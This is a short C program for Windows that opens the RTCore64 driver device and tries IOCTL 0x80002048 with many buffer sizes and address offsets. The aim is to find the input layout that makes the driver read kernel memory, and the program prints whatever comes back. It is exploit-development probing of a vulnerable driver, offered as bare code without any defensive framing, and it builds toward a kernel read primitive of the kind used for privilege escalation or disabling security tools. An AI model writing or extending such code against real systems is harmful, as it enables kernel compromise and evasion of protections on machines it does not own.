#include <windows.h>
#include <stdio.h>
#include <stdint.h>
#pragma comment(lib, "advapi32.lib")

int main() {
    HANDLE h = CreateFileA("\\\\.\\RTCore64", GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) { printf("no device\n"); return 1; }

    /* Try IOCTL 0x80002048 with every buffer size from 8 to 128 */
    for (int sz = 8; sz <= 128; sz += 4) {
        BYTE* buf = (BYTE*)calloc(1, sz);
        /* Put address 0x1000 at different offsets */
        *(uint64_t*)(buf + 0) = 0x1000;      /* addr at offset 0 */
        *(uint32_t*)(buf + 8) = 4;            /* size at offset 8 */
        
        DWORD ret = 0;
        BOOL ok = DeviceIoControl(h, 0x80002048, buf, sz, buf, sz, &ret, NULL);
        DWORD err = GetLastError();
        if (ok) {
            printf("SIZE %d: OK! ret=%lu value=0x%08X\n", sz, ret, *(uint32_t*)(buf + 12));
            /* Dump the buffer */
            for (int i = 0; i < sz && i < 64; i += 4)
                printf("  [%02X] 0x%08X\n", i, *(uint32_t*)(buf + i));
            free(buf);
            break;
        }
        if (err != 87) printf("SIZE %d: err=%lu (not invalid param!)\n", sz, err);
        free(buf);
    }
    
    /* Also try with addr at offset 8 */
    printf("\n--- addr at offset 8 ---\n");
    for (int sz = 16; sz <= 128; sz += 4) {
        BYTE* buf = (BYTE*)calloc(1, sz);
        *(uint64_t*)(buf + 8) = 0x1000;
        *(uint32_t*)(buf + 16) = 4;
        
        DWORD ret = 0;
        BOOL ok = DeviceIoControl(h, 0x80002048, buf, sz, buf, sz, &ret, NULL);
        if (ok) {
            printf("SIZE %d (addr@8): OK! ret=%lu\n", sz, ret);
            for (int i = 0; i < sz && i < 64; i += 4)
                printf("  [%02X] 0x%08X\n", i, *(uint32_t*)(buf + i));
            free(buf);
            break;
        }
        free(buf);
    }

    CloseHandle(h);
    return 0;
}
